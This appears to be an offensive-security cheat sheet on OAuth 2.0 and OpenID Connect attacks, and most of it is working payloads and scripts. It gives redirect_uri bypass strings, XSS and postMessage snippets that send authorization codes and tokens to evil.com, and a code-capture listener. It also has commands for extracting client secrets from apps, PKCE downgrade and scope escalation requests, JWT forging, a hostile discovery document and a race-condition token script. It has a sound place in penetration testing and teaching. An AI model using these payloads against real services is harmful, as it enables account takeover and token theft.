# OAuth Attacks

> OAuth 2.0 is the industry standard for delegated authorization, widely used for single sign-on (SSO), social login, and API access. Misconfigurations and implementation flaws in OAuth flows can lead to account takeover, unauthorized data access, and full application compromise. OAuth vulnerabilities are especially dangerous because they often affect the trust boundary between identity providers (IdPs) and relying parties (RPs).

## Summary

* [Tools](#tools)
* [OAuth 2.0 Flow Overview](#oauth-20-flow-overview)
* [redirect_uri Manipulation](#redirect_uri-manipulation)
    * [Open Redirect Chains](#open-redirect-chains)
    * [Parameter Pollution](#parameter-pollution)
    * [Path Traversal and Subdomain Tricks](#path-traversal-and-subdomain-tricks)
* [Authorization Code Theft](#authorization-code-theft)
* [State Parameter CSRF](#state-parameter-csrf)
* [PKCE Downgrade](#pkce-downgrade)
* [Token Leakage](#token-leakage)
    * [Referer Header Leakage](#referer-header-leakage)
    * [Browser History and Logs](#browser-history-and-logs)
    * [Postmessage Leakage](#postmessage-leakage)
* [Scope Manipulation](#scope-manipulation)
* [Implicit Flow Attacks](#implicit-flow-attacks)
* [Client Credential Theft](#client-credential-theft)
* [JWT Bearer Assertion Attacks](#jwt-bearer-assertion-attacks)
* [OpenID Connect Attacks](#openid-connect-attacks)
    * [ID Token Manipulation](#id-token-manipulation)
    * [Nonce Replay](#nonce-replay)
    * [UserInfo Endpoint Abuse](#userinfo-endpoint-abuse)
    * [Discovery Document Manipulation](#discovery-document-manipulation)
* [SAML to OAuth Relay](#saml-to-oauth-relay)
* [Race Conditions in OAuth](#race-conditions-in-oauth)
* [Labs](#labs)
* [References](#references)


## Tools

* [PortSwigger Burp Suite](https://portswigger.net/burp) — Intercepting proxy for OAuth flow analysis
* [oauth-tools/oauthscan](https://github.com/nicholaskross/oauthscan) — OAuth misconfiguration scanner
* [daffainfo/AllAboutBugBounty](https://github.com/daffainfo/AllAboutBugBounty) — Bug bounty OAuth cheatsheets
* [jwt_tool](https://github.com/ticarpi/jwt_tool) — For JWT-based OAuth token manipulation
* [ngrok](https://ngrok.com/) — Tunnel for receiving OAuth callbacks during testing
* [mitmproxy](https://mitmproxy.org/) — HTTPS proxy for inspecting OAuth token exchanges
* [Postman](https://www.postman.com/) — API client with built-in OAuth flows for testing


## OAuth 2.0 Flow Overview

```
Authorization Code Flow (most secure):

    User          Client (RP)         Auth Server (IdP)
     |                |                      |
     |-- Login ------>|                      |
     |                |-- Auth Request ------>|
     |                |   (client_id,         |
     |                |    redirect_uri,      |
     |                |    scope, state,      |
     |                |    code_challenge)    |
     |<------ Consent Page ------------------|
     |-- Approve --->|                       |
     |<-- Redirect --|-- code + state ------>|
     |                |                      |
     |                |-- Token Request ---->|
     |                |   (code,             |
     |                |    client_secret,    |
     |                |    code_verifier)    |
     |                |<-- access_token -----|
     |                |    (+ refresh_token) |
     |<-- Logged In --|                      |

Key Attack Surfaces:
1. redirect_uri validation
2. state parameter (CSRF protection)
3. Authorization code interception
4. Token exchange and storage
5. PKCE implementation
6. Scope enforcement
```


## redirect_uri Manipulation

The `redirect_uri` parameter controls where the authorization code or token is sent. Weak validation allows an attacker to redirect the code/token to a server they control.

### Open Redirect Chains

```http
# Exact match bypass using an open redirect on the allowed domain
# If the app has an open redirect at /redirect?url=
https://auth.target.com/authorize?
  client_id=CLIENT_ID&
  redirect_uri=https://target.com/redirect?url=https://evil.com&
  response_type=code&
  scope=openid&
  state=random123

# The auth server allows redirect_uri=https://target.com/* (prefix match)
# The /redirect endpoint forwards to evil.com with the code

# Common open redirects on the allowed domain
https://target.com/redirect?url=https://evil.com
https://target.com/login?next=https://evil.com
https://target.com/logout?return_to=https://evil.com
https://target.com/go?link=https://evil.com
https://target.com/sso?returnUrl=https://evil.com
```

### Parameter Pollution

```http
# Duplicate redirect_uri parameters
redirect_uri=https://target.com/callback&redirect_uri=https://evil.com/callback

# Encoded redirect_uri
redirect_uri=https://target.com/callback%23@evil.com
redirect_uri=https://target.com/callback%2F..%2F..%2F@evil.com

# Fragment injection (token in fragment won't be sent to server but JS can read it)
redirect_uri=https://target.com/callback#evil_fragment

# Null byte injection
redirect_uri=https://target.com/callback%00.evil.com

# URI scheme confusion
redirect_uri=https://evil.com\@target.com/callback
redirect_uri=https://evil.com%40target.com/callback
```

### Path Traversal and Subdomain Tricks

```http
# Path traversal
redirect_uri=https://target.com/callback/../../../evil-path
redirect_uri=https://target.com/callback/..%2f..%2f..%2fevil

# Subdomain tricks (if validation checks *.target.com)
redirect_uri=https://evil.target.com/callback
redirect_uri=https://target.com.evil.com/callback
redirect_uri=https://evil-target.com/callback

# @ confusion
redirect_uri=https://target.com@evil.com/callback
redirect_uri=https://evil.com#@target.com/callback
redirect_uri=https://evil.com\.target.com/callback

# Port variation
redirect_uri=https://target.com:8443/callback
redirect_uri=https://target.com:443@evil.com/callback

# Case sensitivity
redirect_uri=https://TARGET.COM/callback
redirect_uri=https://Target.Com/CALLBACK

# IP address vs hostname
redirect_uri=https://93.184.216.34/callback   (target.com's IP)

# Localhost for local apps
redirect_uri=http://localhost:1234/callback
redirect_uri=http://127.0.0.1:1234/callback
redirect_uri=http://[::1]:1234/callback
```


## Authorization Code Theft

```
Attack scenarios for intercepting the authorization code:

1. redirect_uri manipulation (see above) — code sent to attacker's server

2. Referer leakage — code in URL leaks via Referer header
   - User lands on: https://target.com/callback?code=AUTH_CODE
   - Page loads external resource: <img src="https://evil.com/pixel.gif">
   - Referer header sent: https://target.com/callback?code=AUTH_CODE

3. XSS on callback page — steal code from URL
   <script>
   const params = new URLSearchParams(window.location.search);
   fetch('https://evil.com/steal?code=' + params.get('code'));
   </script>

4. Man-in-the-middle (non-HTTPS redirect_uri)
   - Some implementations allow http:// redirect URIs
   - Code intercepted in transit

5. Browser history / shared computer
   - Authorization code visible in URL bar and browser history
   - On shared computers, next user can see/use the code

6. Code not bound to client
   - Attacker obtains code via any leak
   - Exchanges code at token endpoint (if client_secret is weak/leaked)
```

```bash
# Set up a listener to capture authorization codes
# Start ngrok tunnel
ngrok http 8080

# Simple Python server to capture codes
python3 -c "
from http.server import HTTPServer, BaseHTTPRequestHandler
import urllib.parse

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        query = urllib.parse.urlparse(self.path).query
        params = urllib.parse.parse_qs(query)
        if 'code' in params:
            print(f'[+] Captured code: {params[\"code\"][0]}')
            if 'state' in params:
                print(f'[+] State: {params[\"state\"][0]}')
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b'Authorization successful!')

HTTPServer(('0.0.0.0', 8080), Handler).serve_forever()
"
```


## State Parameter CSRF

The `state` parameter prevents CSRF attacks on the OAuth flow. When missing or improperly validated, an attacker can force a victim to link the attacker's account.

```
Attack (missing state):
1. Attacker initiates OAuth flow, gets authorization code
2. Attacker crafts URL: https://target.com/callback?code=ATTACKER_CODE
3. Victim clicks the link (or via img/iframe injection)
4. Victim's account is now linked to attacker's OAuth account
5. Attacker logs in via OAuth → accesses victim's account

Attack (predictable state):
1. If state = MD5(session_id) or state = timestamp
2. Attacker predicts state value
3. Crafts callback URL with predicted state
```

```http
# Check if state parameter is required
# Remove state from the authorization request
GET /authorize?client_id=ID&redirect_uri=URI&response_type=code&scope=openid HTTP/1.1
# If the flow completes without state → vulnerable

# Check if state is validated on callback
GET /callback?code=VALID_CODE HTTP/1.1
# If accepted without state → vulnerable

# Check for static/predictable state
# Make multiple requests and compare state values
# state=12345 (always the same) → predictable
# state=1700000001, state=1700000002 (sequential) → predictable
```


## PKCE Downgrade

PKCE (Proof Key for Code Exchange) prevents authorization code interception. If the server doesn't enforce PKCE, an attacker can downgrade the flow.

```http
# Normal PKCE flow
# Step 1: Generate code_verifier and code_challenge
code_verifier = "dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk"
code_challenge = BASE64URL(SHA256(code_verifier))

# Step 2: Authorization request with PKCE
GET /authorize?
  client_id=ID&
  redirect_uri=URI&
  code_challenge=E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM&
  code_challenge_method=S256&
  response_type=code HTTP/1.1

# PKCE Downgrade attack:
# Simply omit code_challenge from the authorization request
GET /authorize?
  client_id=ID&
  redirect_uri=URI&
  response_type=code HTTP/1.1

# If the server still issues a code → PKCE is not enforced
# Token exchange without code_verifier
POST /token HTTP/1.1
grant_type=authorization_code&
code=STOLEN_CODE&
redirect_uri=URI&
client_id=ID

# Downgrade code_challenge_method from S256 to plain
code_challenge_method=plain
# code_challenge = code_verifier (no hashing)
# Attacker who intercepts the challenge can derive the verifier
```


## Token Leakage

### Referer Header Leakage

```
# Access token in URL fragment (implicit flow)
https://target.com/callback#access_token=TOKEN&token_type=bearer

# If the callback page has external resources:
<img src="https://analytics.com/pixel.gif">
<script src="https://cdn.example.com/lib.js">

# JavaScript can read the fragment and leak it
# Third-party scripts on the callback page can steal the token
```

### Browser History and Logs

```
# Tokens in URL are stored in:
1. Browser history
2. Browser autocomplete suggestions
3. Server access logs (if token in query string, not fragment)
4. Proxy logs (corporate proxies)
5. Browser extensions with page access
6. Shared browsing history (synced browsers)
7. Referrer headers to external resources

# Server-side log leakage
# Check if the target logs full URLs with tokens:
access.log: GET /callback?code=abc123&state=xyz 200
# Authorization codes in server logs remain valid until exchanged
```

### Postmessage Leakage

```javascript
// OAuth popup flow with postMessage
// Parent page opens popup for OAuth login
const popup = window.open('https://auth.target.com/authorize?...');

// If popup sends token via postMessage without origin check:
// Attacker page:
window.addEventListener('message', (event) => {
    // No origin check → capture token from any sender
    console.log('Stolen token:', event.data.access_token);
    fetch('https://evil.com/steal?token=' + event.data.access_token);
});

// Or if popup checks parent origin insufficiently:
// Attacker opens their own page at https://evil.com
// that opens the OAuth popup
// popup sends token back to evil.com instead of legitimate parent
```


## Scope Manipulation

```http
# Request more scopes than authorized
GET /authorize?
  client_id=ID&
  redirect_uri=URI&
  scope=openid+profile+email+admin+write:users+read:billing&
  response_type=code HTTP/1.1

# Scope escalation via token refresh
POST /token HTTP/1.1
grant_type=refresh_token&
refresh_token=REFRESH_TOKEN&
scope=openid+profile+email+admin+write:all

# If the server doesn't validate that refreshed scope ≤ original scope → escalation

# Scope bypass via different grant types
# Client may be allowed "read" scope via authorization_code
# but client_credentials grant may give broader access
POST /token HTTP/1.1
grant_type=client_credentials&
client_id=ID&
client_secret=SECRET&
scope=admin+write:all

# Scope injection
scope=openid%20profile%20admin
scope=openid profile admin/*
scope=openid+profile+admin
```


## Implicit Flow Attacks

The implicit flow returns tokens directly in the URL fragment, making them vulnerable to various attacks.

```
# Token exposed in URL
https://target.com/callback#access_token=eyJ...&token_type=bearer&expires_in=3600

Attacks:
1. Access token in browser history
2. Access token leaked via Referer header
3. Access token accessible to malicious JavaScript
4. No code-to-token exchange means no client authentication
5. No refresh tokens means frequent re-authorization
6. Token replay — no mechanism to bind token to client
```

```http
# Force implicit flow even if authorization code flow is intended
# Change response_type from "code" to "token"
GET /authorize?
  client_id=ID&
  redirect_uri=URI&
  response_type=token&
  scope=openid HTTP/1.1

# If the server supports both flows and the client doesn't validate → token leaked

# Mix response types
response_type=code+token        # Hybrid flow
response_type=id_token+token    # OpenID Connect implicit
response_type=id_token          # ID token only
```


## Client Credential Theft

```
# Common places where client_secret is exposed:

1. Mobile app source code (decompile APK/IPA)
   - apktool d app.apk
   - grep -r "client_secret" ./app/
   - strings app.apk | grep -i secret

2. JavaScript source code
   - View source, search for client_id, client_secret
   - Check webpack bundles, source maps
   - /static/js/*.js, /build/main.js, *.js.map

3. Version control
   - .git/config, .env, config.yml
   - git log --all --full-history -- "*.env"

4. API responses
   - /api/config, /api/settings
   - /.well-known/openid-configuration
   - /swagger.json, /api-docs

5. Network traffic
   - client_secret in POST body (token endpoint)
   - Basic auth header: Base64(client_id:client_secret)

6. Error messages
   - Verbose errors may expose configuration
```

```bash
# Extract OAuth credentials from a mobile app
apktool d target.apk -o decompiled/
grep -rn "client_id\|client_secret\|api_key\|oauth" decompiled/
grep -rn "redirect_uri\|token_endpoint\|authorize" decompiled/

# From JavaScript bundles
curl -s https://target.com/static/js/main.js | grep -oE '"client_[a-z_]*":"[^"]*"'
curl -s https://target.com/static/js/main.js.map | python3 -m json.tool | grep -i oauth

# Test stolen credentials
curl -X POST https://auth.target.com/token \
     -d "grant_type=client_credentials&client_id=STOLEN_ID&client_secret=STOLEN_SECRET&scope=admin"
```


## JWT Bearer Assertion Attacks

```http
# JWT bearer grant type
POST /token HTTP/1.1
Content-Type: application/x-www-form-urlencoded

grant_type=urn:ietf:params:oauth:grant-type:jwt-bearer&
assertion=FORGED_JWT&
scope=admin

# If the server accepts JWTs signed with weak algorithms or leaked keys:
# 1. Obtain the signing key (see JWT Attacks section)
# 2. Forge a JWT with admin claims
# 3. Exchange it for an access token

# Service account impersonation (Google Cloud, Azure AD)
# Forge a JWT claiming to be a service account
{
  "iss": "service-account@project.iam.gserviceaccount.com",
  "sub": "admin@domain.com",
  "aud": "https://oauth2.googleapis.com/token",
  "iat": 1700000000,
  "exp": 1700003600,
  "scope": "https://www.googleapis.com/auth/admin.directory.user"
}
```


## OpenID Connect Attacks

### ID Token Manipulation

```bash
# ID token is a JWT — all JWT attacks apply
# Decode and inspect
python3 jwt_tool.py ID_TOKEN

# Check for unverified signature
# Modify claims and re-sign with none algorithm
python3 jwt_tool.py ID_TOKEN -X a -I -pc sub -pv "admin"

# Swap tokens between services
# ID token from Service A may be accepted by Service B
# if they share the same IdP and don't validate audience
```

### Nonce Replay

```http
# Nonce prevents token replay in OpenID Connect
# If nonce is not validated:
1. Capture a valid ID token with its nonce
2. Replay the ID token to authenticate again
3. If the server doesn't track used nonces → replay works

# If nonce is predictable:
# nonce=12345, nonce=12346, nonce=timestamp
# Forge requests with predicted nonce values
```

### UserInfo Endpoint Abuse

```http
# UserInfo returns claims based on the access token
GET /userinfo HTTP/1.1
Authorization: Bearer ACCESS_TOKEN

# If the access token isn't properly validated:
# - Use expired tokens
# - Use tokens from different clients
# - Use tokens with insufficient scope

# SSRF via UserInfo
# If the RP fetches UserInfo from a URL the attacker controls:
# Attacker sets their own userinfo_endpoint → SSRF
```

### Discovery Document Manipulation

```http
# OpenID Connect discovery document
GET /.well-known/openid-configuration HTTP/1.1

# If the RP fetches this dynamically from an attacker-influenced URL:
{
  "issuer": "https://evil.com",
  "authorization_endpoint": "https://evil.com/authorize",
  "token_endpoint": "https://evil.com/token",
  "userinfo_endpoint": "https://evil.com/userinfo",
  "jwks_uri": "https://evil.com/jwks.json"
}
# Attacker controls all endpoints → full token theft and forgery
```


## SAML to OAuth Relay

```
# When an application supports both SAML and OAuth/OIDC:

1. SAML assertion manipulation → obtain OAuth token
   - Modify SAML NameID to impersonate another user
   - Use the manipulated SAML assertion to get an OAuth token
   - The OAuth layer trusts the SAML IdP's assertion

2. Protocol downgrade
   - Application supports SAML 2.0 and OAuth 2.0
   - SAML may have weaker validation in some implementations
   - Obtain access through the weaker protocol

3. IdP confusion
   - Register a rogue IdP that issues valid SAML assertions
   - Exchange these assertions for OAuth tokens at the SP
   - If the SP doesn't properly validate the IdP → account access

# SAML assertion → OAuth token exchange
POST /token HTTP/1.1
Content-Type: application/x-www-form-urlencoded

grant_type=urn:ietf:params:oauth:grant-type:saml2-bearer&
assertion=BASE64_ENCODED_SAML_ASSERTION&
scope=openid+profile
```


## Race Conditions in OAuth

```python
import asyncio, aiohttp

async def race_code_exchange():
    """
    Race condition: exchange the same authorization code multiple times.
    If the server doesn't atomically invalidate the code,
    multiple tokens may be issued.
    """
    url = "https://target.com/oauth/token"
    data = {
        "grant_type": "authorization_code",
        "code": "CAPTURED_CODE",
        "redirect_uri": "https://target.com/callback",
        "client_id": "CLIENT_ID",
        "client_secret": "CLIENT_SECRET"
    }

    async with aiohttp.ClientSession() as session:
        tasks = [session.post(url, data=data) for _ in range(20)]
        responses = await asyncio.gather(*tasks)
        for i, r in enumerate(responses):
            body = await r.json()
            if "access_token" in body:
                print(f"[{i}] Token: {body['access_token'][:30]}...")

asyncio.run(race_code_exchange())
```

```
# Other OAuth race conditions:
1. Code exchange: exchange code multiple times before invalidation
2. Token refresh: refresh same token concurrently → multiple valid tokens
3. Account linking: link same OAuth account to multiple local accounts
4. Consent: approve+deny simultaneously → inconsistent state
```


## Labs

* [PortSwigger — OAuth Authentication](https://portswigger.net/web-security/oauth)
* [PortSwigger — Forced OAuth Profile Linking](https://portswigger.net/web-security/oauth/lab-oauth-forced-oauth-profile-linking)
* [PortSwigger — OAuth Account Hijacking via redirect_uri](https://portswigger.net/web-security/oauth/lab-oauth-account-hijacking-via-redirect-uri)
* [PortSwigger — Stealing OAuth Access Tokens via Open Redirect](https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-an-open-redirect)
* [PortSwigger — SSRF via OpenID Dynamic Client Registration](https://portswigger.net/web-security/oauth/openid/lab-oauth-ssrf-via-openid-dynamic-client-registration)
* [PortSwigger — Stealing Codes via Referer](https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-a-proxy-page)
* [Google Gruyere — OAuth Exercises](https://google-gruyere.appspot.com/)
* [OWASP WebGoat — OAuth Lessons](https://owasp.org/www-project-webgoat/)


## References

* [PortSwigger — OAuth 2.0 Authentication Vulnerabilities](https://portswigger.net/web-security/oauth)
* [OWASP — Testing for OAuth Weaknesses](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/05-Authorization_Testing/05-Testing_for_OAuth_Weaknesses)
* [RFC 6749 — The OAuth 2.0 Authorization Framework](https://datatracker.ietf.org/doc/html/rfc6749)
* [RFC 7636 — PKCE](https://datatracker.ietf.org/doc/html/rfc7636)
* [RFC 6819 — OAuth 2.0 Threat Model](https://datatracker.ietf.org/doc/html/rfc6819)
* [HackTricks — OAuth Attacks](https://book.hacktricks.xyz/pentesting-web/oauth-to-account-takeover)
* [PayloadsAllTheThings — OAuth](https://github.com/swisskyrepo/PayloadsAllTheThings)
* [Aaron Parecki — OAuth 2.0 Simplified](https://www.oauth.com/)
* [Daniel Fett — OAuth Security Workshop Papers](https://danielfett.de/)
